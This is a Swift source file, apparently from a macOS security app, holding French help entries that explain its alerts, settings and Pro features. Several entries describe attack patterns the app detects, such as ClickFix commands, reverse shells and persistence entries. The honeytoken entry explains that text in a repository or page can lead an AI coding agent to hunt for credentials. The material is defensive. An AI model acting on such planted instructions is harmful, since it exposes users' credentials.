                1. Identifiez les fichiers ou apps que vous venez de télécharger ou d'exécuter et supprimez-les.
                2. Effectuez une analyse ClamAV et l'audit de sécurité, et vérifiez les enregistrements de démarrage automatique (LaunchAgents) à la recherche de quoi que ce soit de suspect.
                3. Une fois en sécurité, levez le confinement depuis la fenêtre d'urgence.
                4. L'état est également disponible via l'outil MCP `get_runtime_threat_status`.
                """
            ),
            LocalizedEntry(
                id: "alert_gatekeeper_block",
                title: "🛡️ Gatekeeper a empêché l'exécution d'une app non signée",
                summary: "Un enregistrement indiquant que Gatekeeper de macOS a empêché le lancement d'une app sans signature ni notarisation. Il n'est pas notifié ; il reste seulement dans l'historique des notifications (il apparaissait à chaque exécution d'un outil de développement et ne pouvait pas être jugé d'après son contenu). Pas de coupure automatique.",
                details: """
                • Cause : vous avez tenté d'ouvrir une app non signée provenant d'Internet ou votre propre version de développement.
                • Défense automatique : aucune (seulement dans l'historique des notifications). La coupure liée à XProtect ne s'engage que lorsque XProtect détecte réellement un malware.
                """,
                recommendation: """
                1. Si vous la reconnaissez (par exemple votre propre version), aucune action n'est nécessaire.
                2. Sinon, vérifiez l'autorité de signature avec « Analyser la sécurité du fichier/de l'app… » et supprimez-la en cas de doute.
                """
            ),
            LocalizedEntry(
                id: "alert_clickfix_command",
                title: "🚨 Exécution de commande suspecte détectée / ⚠️ Commande suspecte détectée dans le presse-papiers",
                summary: "Affichée lorsqu'une commande correspondant à la technique ClickFix a été exécutée dans Terminal (détectée depuis l'historique du shell) ou copiée dans le presse-papiers.",
                details: """
                • Cause : vous avez été amené à une fausse vérification ou une fausse page d'erreur disant « exécutez cette commande pour résoudre le problème ». Les lignes de shell inversé et le contenu décodé en Base64 envoyé directement dans un shell ou osascript sont signalés.
                • Défense automatique (exécutée dans Terminal, Pro, désactivée par défaut) : confinement Air-Gap (le Wi-Fi n'est pas désactivé), rétabli automatiquement en 10 minutes maximum. Si l'URL de la commande correspond à un installateur officiel connu (rustup, Docker, Homebrew, uv/astral, deno, bun ou nvm), une alerte simplement informative est envoyée au lieu de couper le réseau.
                • Défense automatique (copiée, activée par défaut) : le presse-papiers est vidé immédiatement.
                """,
                recommendation: """
                1. Si vous l'avez seulement copiée, fermez cette page Web et ne collez ni n'exécutez rien.
                2. Si vous l'avez exécutée, vérifiez que votre trousseau, vos mots de passe enregistrés dans le navigateur et vos portefeuilles de cryptomonnaies sont en sécurité, et changez les mots de passe importants depuis un autre appareil de confiance.
                3. Vérifiez les enregistrements de démarrage automatique (LaunchAgents / Daemons) à la recherche de quoi que ce soit de suspect et lancez une analyse ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_persistence_item",
                title: "🚨 Nouvel enregistrement de démarrage automatique détecté",
                summary: "Affichée lorsqu'un nouveau LaunchAgent / LaunchDaemon a été enregistré et jugé suspect (lance directement un interpréteur de script, possède une signature invalide, etc.).",
                details: """
                • Cause : un malware tel qu'un voleur d'informations s'enregistrant pour survivre aux redémarrages, ou un installateur d'app en ajoutant un.
                • Défense automatique : notification uniquement (l'enregistrement lui-même ne peut pas être empêché). La notification affiche le chemin du plist et la raison.
                """,
                recommendation: """
                1. Vérifiez si vous venez d'installer vous-même une app. Si oui, aucune action n'est nécessaire.
                2. Sinon, supprimez le plist affiché dans la notification ainsi que le script ou l'app qu'il lance.
                3. Redémarrez ensuite le Mac et effectuez une analyse ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_new_startup_script",
                title: "🚨 Entrée suspecte détectée à un endroit qui s'exécute automatiquement",
                summary: "Affichée lorsqu'une ligne suspecte apparaît dans un fichier de démarrage du shell (comme `.zshrc`), `~/.ssh/rc`, un script périodique, un hook git ou un script d'action de dossier, ou lorsqu'un hook d'ouverture ou de fermeture de session suspect est défini.",
                details: """
                • Cause : un logiciel malveillant, tel qu'un infostealer, qui s'inscrit pour s'exécuter à chaque ouverture de session ou démarrage, ou bien vous-même ou un outil que vous utilisez avez modifié le fichier.
                • Défense automatique : notification uniquement (l'écriture elle-même ne peut pas être empêchée). La notification indique le chemin du fichier, la ligne suspecte et le motif.
                """,
                recommendation: """
                1. Vérifiez si vous venez de modifier ce fichier ou d'installer un outil. Si oui, aucune action n'est nécessaire.
                2. Sinon, supprimez la ligne indiquée dans la notification. Pour un hook d'ouverture ou de fermeture de session, retirez le réglage du hook lui-même.
                3. Supprimez aussi le programme appelé par cette ligne, redémarrez le Mac et lancez une analyse ClamAV.
                """
            ),
            LocalizedEntry(
                id: "alert_reverse_shell",
                title: "🐚 Reverse shell suspecté détecté",
                summary: "L'entrée et la sortie d'un shell ou d'un interpréteur sont reliées à une connexion vers un serveur externe. Un attaquant contrôle peut-être ce Mac à distance.",
                details: """
                • Contenu de la notification : le chemin et le PID du programme, l'adresse du pair, le processus parent et la ligne de commande.
                • Causes courantes : le script d'installation d'un paquet malveillant, une commande ClickFix collée après une fausse page d'erreur, ou une commande exécutée par un agent IA induit en erreur. Un outil de contrôle à distance légitime qui confie un shell à un serveur externe peut aussi la déclencher.
                • Réponse automatique : notification seule. Ni le processus ni le réseau ne sont arrêtés.
                """,
                recommendation: """
                1. Lisez le chemin, le processus parent et la commande de la notification et vérifiez s'il s'agit de votre propre action.
                2. Si vous ne la reconnaissez pas, coupez le Wi-Fi ou débranchez le câble, puis terminez le processus.
                3. Cherchez d'où il a été lancé (processus parent, commande exécutée juste avant, journal de l'enregistreur d'exécution des processus = feat_exec_recorder) et changez les identifiants qui ont pu fuiter.
                4. S'il s'agit d'un usage que vous reconnaissez, autorisez-le avec « Ajouter la dernière détection de reverse shell à la liste d'autorisation… ».
                """
            ),
            LocalizedEntry(
                id: "alert_network_settings_changed",
                title: "🌐 Les réglages réseau ont changé",
                summary: "Les serveurs DNS, le routeur ou la configuration automatique du proxy (PAC) distribués par le réseau connecté diffèrent de ce que le même réseau avait donné auparavant. Un faux serveur DHCP ou une attaque de l'homme du milieu par WPAD est possible.",
                details: """
                • Contenu de la notification : le nom du réseau, et le serveur DNS, le routeur ou l'hôte PAC jamais vu, ou l'activation de WPAD.
                • Un serveur DNS ajouté aux réglages enregistrés d'un service (affiché avec le nom du service) : il a été écrit par `networksetup -setdnsservers` ou par le panneau Réseau, par vous, un administrateur ou un programme, et on ne peut pas savoir lequel. Si ce n'est pas vous, rétablissez les serveurs DNS dans Réglages Système > Réseau.
                • Causes anodines : routeur remplacé, changement de fournisseur ou de réglages ; un administrateur qui a modifié les réglages d'un réseau d'entreprise ou d'école.
                • Réponse automatique : notification seule. Aucun réglage n'est modifié et aucun trafic bloqué. La même notification n'est envoyée qu'une fois.
                """,
                recommendation: """
                1. Si vous savez avoir changé de routeur ou de fournisseur, acceptez avec « Mettre à jour la référence des réglages réseau avec l'état actuel… ».
                2. Sinon, cessez d'utiliser ce réseau et passez à une connexion de confiance, comme le réseau mobile.
                3. Si WPAD a été activé, désactivez la « détection automatique du proxy » dans Réglages Système > Réseau > votre connexion > Détails > Proxys.
                """
            ),
            LocalizedEntry(
                id: "alert_docker_risk",
                title: "⚠️ Configuration de conteneur Docker risquée détectée",
                summary: "Vous informe qu'un conteneur démarré avec `--privileged` ou avec `docker.sock` monté vient de démarrer.",
                details: """
                • Cause : les conteneurs privilégiés et les montages du socket Docker permettent à un conteneur de contrôler l'hôte, créant un risque d'évasion de conteneur.
                • Défense automatique : aucune (notification uniquement).
                """,
                recommendation: """
                1. Si c'est intentionnel (par exemple un agent de surveillance), aucune action n'est nécessaire.
                2. Sinon, vérifiez le conteneur avec `docker ps` et `docker inspect` et arrêtez-le.
                """
            ),
            LocalizedEntry(
                id: "alert_critical_file_tampering",
                title: "🚨 Altération d'un fichier système critique détectée",
                summary: "Affichée lorsqu'une modification, une suppression ou un nouveau fichier est détecté parmi les fichiers critiques comme sudoers, la configuration SSH, PAM, hosts, ou les authorized_keys de root.",
                details: """
                • Cause : un changement de configuration par un administrateur (`sudo visudo`, modification des réglages SSH), un changement effectué par un logiciel, ou un attaquant élevant ses privilèges ou installant une porte dérobée.
                • Défense automatique : notification uniquement. Le nouvel état n'est jamais accepté automatiquement comme légitime.
                • Lié : « La détection d'altération des fichiers critiques ne fonctionne pas » signifie que les analyses ont échoué de manière répétée car l'assistant privilégié était inaccessible.
                • Indice SSH : la notification ajoute les sessions SSH ouvertes sur la même période (à partir de 30 minutes avant la modification) : source, compte, méthode d'authentification et si la session est toujours ouverte. Ce n'est qu'un indice fondé sur la coïncidence des horaires ; il ne dit pas si cette session a modifié le fichier (ce Mac n'enregistre pas quel processus y a écrit). Si aucune connexion SSH n'a été trouvée, elle l'indique.
                """,
                recommendation: """
                1. Vérifiez si vous ou un administrateur avez modifié les fichiers indiqués dans la notification.
                2. Sinon, recherchez des entrées `NOPASSWD` dans `/etc/sudoers`, des clés inconnues dans `authorized_keys` et similaires, et supprimez-les.
                3. Changez le mot de passe administrateur et lancez l'audit de sécurité.
                """
            ),
            LocalizedEntry(
                id: "alert_log_audit_anomaly",
                title: "🔔 Audit des journaux : lignes d'un type connu détectées",
                summary: "Envoyée par l'audit périodique des journaux quand il trouve des lignes dont le type et la marche à suivre sont clairs, comme des échecs d'authentification et des changements d'autorisations. Le titre indique le type et le nombre.",
                details: """
                • Cause : indiquée par type sur la ligne « Cause » de la notification (par exemple un mauvais mot de passe sudo, une connexion SSH refusée ou un blocage de Gatekeeper).
                • Contenu : la conclusion, l'action, la cause, le programme et sa signature, la première occurrence, la fréquence passée de ce type et la commande de vérification. La gravité est fixée par type.
                • Défense automatique : aucune (notification uniquement).
                """,
                recommendation: """
                1. Si c'était votre action (votre sudo, votre échec de connexion), aucune action n'est nécessaire.
                2. Si vous ne reconnaissez pas l'activité, suivez l'action de la notification et regardez les lignes avec sa commande de vérification.
                3. En cas de doute, utilisez « Copier les éléments pour consultation IA » pour interroger un assistant IA.
                """
            ),
            LocalizedEntry(
                id: "alert_secret_in_clipboard",
                title: "🔑 Clé confidentielle détectée dans le presse-papiers",
                summary: "Vous informe qu'une clé API ou une clé privée (OpenAI, Anthropic, GitHub, AWS, etc.) se trouve dans le presse-papiers.",
                details: """
                • Cause : vous avez copié une clé API, un jeton ou une clé privée.
                • Défense automatique : notification uniquement (le presse-papiers n'est pas vidé).
                """,
                recommendation: """
                1. Faites attention à ne pas la coller par erreur dans un site Web ou un chat IA.
                2. Une fois terminé, copiez un autre texte pour l'écraser.
                3. Si vous l'avez partagée par erreur, révoquez-la et réémettez-la immédiatement dans la console du service.
                """
            ),
            LocalizedEntry(
                id: "alert_honeytoken_access",
                title: "🍯 Accès au honeytoken d'identifiants détecté",
                summary: "Signale qu'un fichier d'identification leurre posé par RoamSwitch (par exemple ~/.aws/credentials) a été lu.",
                details: """
                • Ce que montre la notification : le chemin du fichier leurre, le programme à l'origine de l'accès (chemin et PID), son processus parent et la commande (secrets masqués).
                • Quand l'auteur de l'accès n'a pas pu être identifié : la notification le dit et indique ce qui a été vérifié (les processus ayant le fichier ouvert, le journal d'exécution des processus). Le processus qui a lu s'est souvent déjà terminé ; si l'enregistrement des exécutions est activé, les commandes lancées au même moment sont listées (elles n'ont pas forcément lu le fichier). Si « Enregistrement des processus qui ouvrent des fichiers » est activé (fenêtre « Journal d'exécution des processus »), le processus qui a lu est nommé lui-même, avec son PID, son parent, sa commande et sa signature, et les suppositions sont omises ; s'il est désactivé, en pause pour cause de charge ou pas encore démarré, la notification le dit.
                • Défense automatique : notification et enregistrement uniquement (un leurre associé est ajouté ; le réseau n'est pas coupé).
                • Lorsqu'un agent IA l'a lu : si le processus lecteur ou l'un de ses ancêtres (jusqu'à huit niveaux au-dessus) est un agent de codage IA (claude, codex, gemini, opencode, aider, goose, cursor-agent, openclaw, qwen, crush), l'alerte nomme l'agent et son PID. La cause habituelle est un texte, dans un dépôt, une page ou une issue lus par l'agent, qui lui demandait de chercher des identifiants. L'alerte invite à vérifier les instructions données à l'agent et ce qu'on lui a fait lire.
                """,
                recommendation: """
                1. Regardez le chemin et la commande à l'origine de l'accès et vérifiez si vous l'avez lancé vous-même.
                2. Si vous ne le reconnaissez pas, vérifiez l'emplacement et la signature du programme, arrêtez-le et révoquez puis réémettez les identifiants concernés (clés AWS, clés SSH, authentification Docker, etc.).
                3. Si l'auteur de l'accès est inconnu, activez le journal d'exécution des processus ; ensuite, la notification listera les commandes lancées au même moment (feat_exec_recorder). Pour que le processus qui a lu soit nommé lui-même, activez aussi, dans la même fenêtre, « Enregistrement des processus qui ouvrent des fichiers ».
                """
            ),
            LocalizedEntry(
                id: "alert_airgap_failed",
                title: "🚨 Échec de la coupure réseau automatique",
                summary: "Un avertissement urgent affiché lorsqu'une coupure d'urgence (rançongiciel, usurpation ARP, détection XProtect, ClickFix, etc.) a été tentée mais que le blocage complet pf n'a pas pu être appliqué.",
                details: """
                • Cause : l'assistant privilégié n'a pas répondu (non approuvé, arrêté, ou délai dépassé). Affichée après 3 tentatives échouées.
                • Si l'assistant ne répond pas du tout, le titre est « Coupure réseau automatique non confirmée ».
                • État actuel : le trafic entrant peut être bloqué par le pare-feu applicatif, mais le trafic sortant n'a pas été arrêté.
                """,
                recommendation: """
                1. Désactivez immédiatement le Wi-Fi ou débranchez le câble réseau.
                2. Gérez la menace (fermez les processus, lancez des analyses).
                3. Vérifiez ensuite l'état de l'assistant (faq_helper_troubleshooting).
                """
            ),
        ]
    }

    // MARK: - Settings

    private static func settingsFr() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "set_trusted_networks",
                title: "Réseaux enregistrés & niveaux de protection par réseau",
                summary: "Enregistrez le réseau actuel comme Domicile, Travail, Partage de connexion, etc., et définissez le niveau de protection de chaque réseau (Approuvé / Protection standard / Verrouillage maximal).",
                details: """
                • Enregistrer : Enregistrer le réseau actuel → Enregistrer comme « Domicile » (Approuvé) / Enregistrer comme « Travail » (niveau de protection du réseau : protection standard) / Enregistrer comme « Partage de connexion » (niveau de protection du réseau : protection standard) / Enregistrer avec un nom personnalisé…. Les réseaux sont identifiés par l'adresse MAC de la passerelle.
                • Changer de niveau : sélectionnez le réseau sous « Réseau actuel : … » ou « Réseaux enregistrés (n) » et choisissez 🟢 / 🟡 / 🔴.
                • Renommer ou retirer : Renommer…, Désenregistrer, ou Supprimer.
                """,
                recommendation: "Domicile en tant que 🟢 Approuvé et Travail ou Partage de connexion en tant que 🟡 Protection standard fonctionnent bien. Il est plus sûr de laisser un Wi-Fi de bureau partagé non enregistré, sous Verrouillage maximal."
            ),
            LocalizedEntry(
                id: "set_away_default_level",
                title: "Protection par défaut en déplacement (niveau pour les réseaux non enregistrés)",
                summary: "Choisit le niveau de protection appliqué automatiquement lorsque vous rejoignez un réseau que vous n'avez pas enregistré. Initialement 🔴 Verrouillage maximal.",
                details: """
                • Réglage : « Protection par défaut en déplacement : … » dans le menu, puis 🟢 Approuvé / 🟡 Protection standard / 🔴 Verrouillage maximal.
                • Affecte aussi les fonctions conditionnées par la présence sur un réseau non fiable, comme la Protection DNS contre les menaces (déplacement uniquement), la connexion VPN automatique, l'épinglage ARP/NDP de la passerelle, et la désactivation automatique du Bluetooth.
                """,
                recommendation: "Si vous n'utilisez pas de services de partage ou d'AirDrop en déplacement, il est fortement recommandé de le laisser sur Verrouillage maximal."
            ),
            LocalizedEntry(
                id: "set_manual_override",
                title: "Dérogation manuelle & protection contre l'oubli de rétablissement",
                summary: "Définissez temporairement un niveau de protection à la main pour une durée choisie. Il revient à la détection automatique une fois le délai écoulé ou le réseau changé, afin que vous n'oubliiez pas de rétablir la protection.",
                details: """
                • Réglage : Dérogation manuelle → un niveau (🟢 / 🟡 / 🔴) → une durée.
                • Durées : Jusqu'à la déconnexion (Recommandé), Pendant 1 heure, Pendant 4 heures, Jusqu'à annulation manuelle.
                • Annuler : Dérogation manuelle → Revenir à la détection automatique, ou « 🔄 Annuler la dérogation manuelle (Auto) » en haut du menu.
                • Lever un confinement Air-Gap annule aussi toute dérogation manuelle.
                """,
                recommendation: "Pour assouplir temporairement la protection lors d'une présentation ou d'un travail de développement, utilisez Jusqu'à la déconnexion ou Pendant 1 heure afin de ne jamais rester sans protection en déplacement."
            ),
            LocalizedEntry(
                id: "set_pro_default_guards",
                title: "Protections activées automatiquement avec Pro, et protections optionnelles",
                summary: "Lors de la première activation d'une licence Pro, les protections de défense autonome qui se contentent surtout de notifier, déclenchent rarement de fausses alertes et ne demandent ni autorisation ni réglage supplémentaire sont activées automatiquement. Tout ce qui peut gêner l'usage normal, ou qui demande des autorisations, une configuration ou une communication externe supplémentaires, reste optionnel. Ensuite, le choix d'activation/désactivation que vous faites pour chaque protection est respecté.",
                details: """
                • Activées automatiquement (une fois, lors de la première activation de Pro) : blocage automatique des ports d'écoute inconnus, détection des scans de ports entrants (y compris le blocage automatique de 10 minutes de la source du scan), détection de la force brute SSH (active seulement quand la connexion à distance est activée), détection par fichiers leurres de rançongiciel et détection par entropie, honeytokens d'identifiants, blocage automatique à la détection d'usurpation ARP, déconnexion réseau automatique lors d'une détection de malware par XProtect, audit périodique des journaux, surveillance de l'altération des fichiers système critiques, surveillance de l'altération des fichiers de verrouillage de dépendances, détection des reverse shells et surveillance des changements de réglages réseau. Lorsque les coupures ARP et XProtect sont activées, un avis unique explique la fonction.
                • Activées par défaut avec Pro : Protection Web et E-mail, surveillance des enregistrements de démarrage automatique (LaunchAgent/Daemon), Protection DNS contre les menaces (appliquée uniquement sur les réseaux hors domicile) et Protection des liens (blocage automatique des sites manifestement frauduleux).
                • Désactivées par défaut (optionnelles) : blocage automatique ClickFix, détection des risques Docker, protection physique du port BadUSB, blocage automatique du stockage USB, épinglage ARP/NDP de la passerelle, désactivation automatique du Bluetooth, journal d'exécution des processus, surveillance de l'accès aux identifiants du navigateur, tunnel VPN, appairage du Sensor, vérification active des vulnérabilités et vérification des signatures npm. Chacune peut interrompre l'usage normal (coupure réseau, périphériques de saisie, disques externes, audio), demande une autorisation ou une installation supplémentaire (Accès complet au disque, Accessibilité, blueutil), exige des réglages personnels comme une liste d'autorisations, ou contacte un serveur externe. Le fournisseur de la Protection DNS contre les menaces est votre choix.
                • Activée par défaut même dans l'édition gratuite : protection du presse-papiers (clés API et commandes ClickFix).
                • Les protections ajoutées dans des versions ultérieures reçoivent leur propre valeur par défaut, une seule fois, pour les utilisateurs Pro existants. Une protection que vous désactivez le reste, même si la licence est de nouveau activée. Si la licence est retirée, les protections réservées à Pro sont désactivées, et celles qui étaient activées le redeviennent par défaut à la prochaine activation de Pro.
                • Repères du menu : ✅ signifie que le réglage est activé et que la protection fonctionne. 🟡 signifie qu’elle ne fonctionne qu’en partie (assistant non connecté, extension système en attente d’approbation, fichiers illisibles). ⚠️ signifie que le réglage est activé mais que la protection ne fonctionne pas (Pro inactif, assistant non connecté, entrée illisible, rien à surveiller, aucun leurre placé). La raison figure entre crochets à la fin de l’élément et dans son infobulle. Le même état correspond à liveState et liveStateReason dans `get_guard_status`.
                • Quand la licence ne peut pas être vérifiée au démarrage : si la licence enregistrée n’est pas valide (Pro expiré, émis pour un autre Mac, signature invalide), une notification nomme, peu après le lancement, les protections encore activées mais arrêtées. Juste après la première activation de Pro, une notification indique aussi ce qui s’est activé, ce que vous activez vous-même et ce qui ne fonctionne pas encore (approbation de l’assistant, approbation de l’extension système, accès complet au disque, enregistrement de dossiers à surveiller).
                • Auto-surveillance (redémarrage après un plantage) : désactivée par défaut. Si vous acceptez dans l’élément de menu « Auto-surveillance… », le petit programme de surveillance inclus dans l’app est enregistré comme élément de connexion (une approbation dans Réglages Système peut être nécessaire). Son état figure dans le menu et dans `get_detection_coverage` (liveState et liveStateReason de T1685). On la désactive depuis le même élément ; la désinstallation la retire aussi. Une fois activé, le programme de surveillance démarre aussitôt. Si une approbation est demandée dans Réglages Système, il fonctionne après votre approbation.
                • Quand les notifications macOS ne sont pas autorisées, ou que le style est « Aucun », les alertes ne s’affichent pas à l’écran (elles restent dans l’historique des notifications). Une ligne « Les notifications ne sont pas autorisées… » apparaît en haut du menu et un bandeau dans les fenêtres de diagnostic et d’historique des notifications. Le guide de premier lancement comporte aussi une page sur les notifications et les autorisations nécessaires plus tard (accès complet au disque, extension système, accessibilité, service de localisation).
                """,
                recommendation: "Après avoir activé Pro, vérifiez les marques ✅ dans le menu. Laissez désactivées les protections qui ne correspondent pas à votre usage (par exemple Docker si vous ne l'utilisez pas), et activez ce dont vous avez besoin (par exemple le VPN si vous utilisez souvent le Wi-Fi public)."
            ),
            LocalizedEntry(
                id: "set_usb_whitelist",
                title: "Paramètres de protection USB / BadUSB (liste d'autorisation des claviers & permissions de stockage) (Pro)",
                summary: "Gérez les claviers de confiance et les appareils de stockage USB professionnels dans des listes d'autorisation, et définissez la permission de stockage sur Lecture seule ou « Lecture et écriture ».",
                details: """
                • Ouvrir : « Surveillance des ports et appareils » → « Paramètres de protection USB / BadUSB… ».
                • Claviers : ajoutés lorsque vous choisissez « Faire confiance et autoriser » dans la fenêtre d'approbation ; retirables ici.
                • Stockage : ajouté lorsque vous choisissez « Autoriser en lecture-écriture » ou « Autoriser en lecture seule » dans la boîte de dialogue de connexion ; modifiez la permission ou retirez-le ici. Si vous modifiez un appareil non connecté, débranchez-le et rebranchez-le pour que le changement s'applique.
                • L'analyse ClamAV à la connexion s'exécute aussi pour les appareils autorisés. Elle s'exécute en arrière-plan et l'appareil reste utilisable pendant ce temps.
                """,
                recommendation: "Sur les Mac traitant des données sensibles, enregistrer le stockage en Lecture seule réduit considérablement le risque de fuite de données."
            ),
            LocalizedEntry(
                id: "set_watched_folders",
                title: "Dossiers surveillés par la Protection Web et E-mail (Pro)",
                summary: "Ajoutez, retirez ou réinitialisez les dossiers surveillés par la protection des téléchargements (surveillance FSEvents et analyses automatiques).",
                details: """
                • Dossiers par défaut : `~/Downloads`, `~/Desktop`, `~/Documents`, ainsi que le dossier de téléchargement de Mail.
                • Modifier : « Protection Web et E-mail (Analyse auto des téléchargements) (Pro) » → « 📁 Dossiers surveillés » → « ⚙️ Gérer les dossiers surveillés… ».
                • Réinitialiser : « 🔄 Rétablir par défaut ».
                • L'historique récent des analyses (jusqu'à 5 affichés) et « Effacer l'historique des analyses » se trouvent dans le même menu.
                """,
                recommendation: "Si vous avez modifié l'emplacement où votre navigateur ou vos apps de chat enregistrent les fichiers, assurez-vous d'ajouter ce dossier."
            ),
            LocalizedEntry(
                id: "set_dns_policy",
                title: "Fournisseur et politique de la Protection DNS contre les menaces (Pro)",
                summary: "Choisissez le fournisseur DNS sécurisé qui bloque les domaines malveillants, et quand il s'applique (déplacement uniquement / toujours).",
                details: """
                • Réglage : « Protection DNS contre les menaces (Bloquer malwares et C2) (Pro) » → « Fournisseur DNS : … » et « ⚙️ Politique d'application ».
                • Fournisseurs : Quad9 (Blocage auto des malwares et C2) / Cloudflare Security (1.1.1.2) / AdGuard DNS (Bloquer menaces et pubs) / CleanBrowsing (Filtre de sécurité).
                • Politique : « Wi-Fi non fiable uniquement (Recommandé) » ou « Toujours actif sur tous les réseaux (y compris fiables) ». Avec le déplacement uniquement, les réglages DNS d'origine sont rétablis sur les réseaux fiables.
                • L'élément d'état dans le menu ouvre les réglages réseau afin que vous puissiez confirmer ce qui est appliqué.
                """,
                recommendation: "Pour la plupart des personnes, Quad9 avec la politique réservée au déplacement est un bon choix. Évitez la politique toujours active si vous avez besoin d'un DNS interne d'entreprise."
            ),
            LocalizedEntry(
                id: "set_link_guard_modes",
                title: "Mode, mise à jour automatique, extension système & autorisation temporaire de la Protection des liens (Pro)",
                summary: "Configurez le mode de la Protection des liens, la mise à jour automatique de la liste de menaces, l'état d'approbation de l'extension système, et la manière d'autoriser des sites bloqués par erreur.",
                details: """
                • Mode : « Protection des liens (détection des connexions d'hameçonnage) (Pro) » → « Désactivé », « Demander d'abord (bloquer sans réponse) », ou « Bloquer automatiquement les sites d'hameçonnage manifestes (recommandé) ». Le mode Avertissement ne fonctionne que si l'extension système est active.
                • Mise à jour automatique : cliquez sur « Mise à jour auto : activée (réception seule) » pour la désactiver. Elle continue de fonctionner avec les données intégrées et la détection d'homographe. La version de la liste et le nombre de domaines s'affichent dans le menu.
                • Point d'application : « Application : extension système (compatible DoH) », « Application : solution de repli hosts », « Activation de l'extension système… », ou une erreur d'extension système. Pendant que l'approbation est en attente, « Approuver l'extension système (ouvrir Réglages Système)… » s'affiche.
                • Autoriser/bloquer : « Autoriser une fois (5 min) » sur une notification de blocage et « Autoriser » dans le panneau d'avertissement autorisent chacun le site pendant 5 minutes, et l'autorisation prend fin à l'heure même si l'app est quittée puis rouverte. « Bloquer » dans le panneau d'avertissement est mémorisé.
                """,
                recommendation: "Approuvez l'extension système et utilisez le blocage automatique avec la mise à jour automatique activée pour la protection la plus efficace."
            ),
            LocalizedEntry(
                id: "set_vpn_backend",
                title: "Réglages de backend du tunnel VPN (WireGuard / Tailscale) (Pro)",
                summary: "Choisissez le backend du tunnel VPN, importez une configuration WireGuard, sélectionnez un nœud de sortie Tailscale, et configurez le coupe-circuit.",
                details: """
                • Ouvrir : « Surveillance des ports et appareils » → « Tunnel VPN (anti-MITM sur réseaux non fiables) (Pro) » → « Backend ».
                • WireGuard : « Importer une config WireGuard (.conf)… » → « Connexion auto sur réseaux non fiables ». Également « Se connecter », « Déconnecter » et « Supprimer la config ». L'état affiche par exemple « 🟢 Connecté (dernière poignée de main il y a N s) », et le coupe-circuit est toujours actif. Si `wireguard-tools` est absent, des instructions d'installation s'affichent.
                • Tailscale : choisissez un nœud sous « Exit-Node » (« (aucun — protection désactivée) » pour désactiver). Également « Actualiser les nœuds » et « Actualiser l'état ». « Kill-switch : activé (HTTPS et DNS ne sont pas arrêtés) » est optionnel et désactivé par défaut. HTTPS (port 443), DNS, DHCP, ping et l'UDP utilisé par Tailscale ne sont pas arrêtés.
                • Exemples de lignes d'état : « ⚪️ Non connecté (choisissez « Se connecter ») », « 🟡 Le nœud de sortie sélectionné est hors ligne ».
                """,
                recommendation: "Si vous utilisez déjà Tailscale, choisissez Tailscale ; sinon, la configuration WireGuard de votre fournisseur VPN est l'option la plus simple."
            ),
            LocalizedEntry(
                id: "set_language",
                title: "Langue d'affichage (réponses de l'app et de MCP)",
                summary: "RoamSwitch peut s'afficher dans 10 langues (日本語, English, 简体中文, 繁體中文, 한국어, Deutsch, Français, Español, Italiano, Português). Les réponses du serveur MCP et cette base de connaissances utilisent la même langue.",
                details: """
                • Réglage : choisissez dans le menu sous « Langue / Language ». « Suivre les réglages système » utilise la langue préférée de macOS.
                • MCP : le serveur MCP lit la langue choisie dans l'app. En cas de suivi du système et si la langue système n'est pas prise en charge, les réponses sont en anglais.
                • L'outil `get_app_help` accepte un argument `language` pour choisir la langue de réponse à chaque appel. Les recherches trouvent des correspondances de mots-clés dans n'importe quelle langue.
                """,
                recommendation: "Pour discuter avec votre assistant IA dans une langue différente de celle de l'app, utilisez l'argument `language` de `get_app_help`."
            ),
        ]
    }

    // MARK: - Troubleshooting: setup

    private static func troubleshootingFrSetup() -> [LocalizedEntry] {
        return [
            LocalizedEntry(
                id: "faq_free_vs_pro",
                title: "Différence entre l'édition gratuite et la version Pro à vie",
                summary: "L'édition gratuite inclut, sans limite de temps, le basculement automatique de la protection selon le réseau, l'audit de sécurité, ainsi qu'un ensemble d'outils de vérification manuelle. Pro débloque le confinement automatique, les défenses en temps réel et les avertissements de patrouille.",
                details: """
                [Gratuit]
                • Basculement automatique du filtre de paquets PF à 3 niveaux par réseau, avec refus des connexions entrantes de partage et arrêt d'AirDrop, rétablis automatiquement
                • Audit de sécurité Mac, état de XProtect, et analyse de sécurité de fichier/app
                • Listes des ports exposés et des appareils USB
                • Audit de sécurité des liens, audit manuel des fuites de secrets/clés API, protection du presse-papiers
                • Vérification CVE des paquets, vérification active des vulnérabilités, Audit des journaux de sécurité Mac, historique des notifications
                • Analyses ClamAV manuelles et gestion de la quarantaine
                • Intégration du serveur MCP
                [Pro à vie (achat unique 2 980 ¥ / 19,99 $, jusqu'à 2 Mac)]
                • Détection par fichiers leurres de rançongiciel avec Air-Gap, coupure automatique liée à XProtect, protection ClickFix
                • Blocage automatique des ports d'écoute inconnus, isolement des serveurs de développement
                • Blocage automatique d'usurpation ARP, épinglage ARP/NDP de la passerelle, tunnel VPN (WireGuard / Tailscale), avertissements de jumeau maléfique
                • Protection de clavier BadUSB, blocage automatique du stockage USB
                • Protection Web et E-mail (analyse auto, quarantaine, avertissements Pickle), Protection DNS contre les menaces, Protection des liens
                • Surveillance des enregistrements de démarrage automatique, détection des risques Docker, surveillance de l'altération des fichiers critiques, audit périodique des journaux
                • Désactivation automatique du Bluetooth, notifications de menace en temps réel, avertissements de patrouille, mises à jour des définitions et analyses planifiées, export CSV des journaux
                """,
                recommendation: "Choisissez Pro si vous avez besoin de confinement automatique, de défense en temps réel et de surveillance en arrière-plan."
            ),
            LocalizedEntry(
                id: "faq_homebrew_clamav",
                title: "Configurer ClamAV (analyse antivirus) et Homebrew",
                summary: "L'analyse antivirus utilise ClamAV, un logiciel open source installable avec Homebrew. Sans lui, l'intégration XProtect et toutes les fonctionnalités propres à RoamSwitch continuent de fonctionner.",
                details: """
                • Homebrew : le gestionnaire de paquets pour macOS (https://brew.sh/).
                • Étapes :
                  1. Exécutez dans Terminal la commande d'installation officielle de Homebrew (indiquée sur https://brew.sh/).
                  2. Exécutez `brew install clamav`. « 📥 Installer ClamAV via Homebrew… » dans le menu ouvre aussi des instructions.
                  3. Choisissez « 🛡️ ClamAV (Antivirus gratuit) » → « 🔄 Mettre à jour la base virale maintenant ».
                • Activés par ClamAV : analyse rapide (Téléchargements/Bureau), analyse de dossier, analyses dans la Protection Web et E-mail et pour le stockage USB, ainsi que l'analyse planifiée de la patrouille.
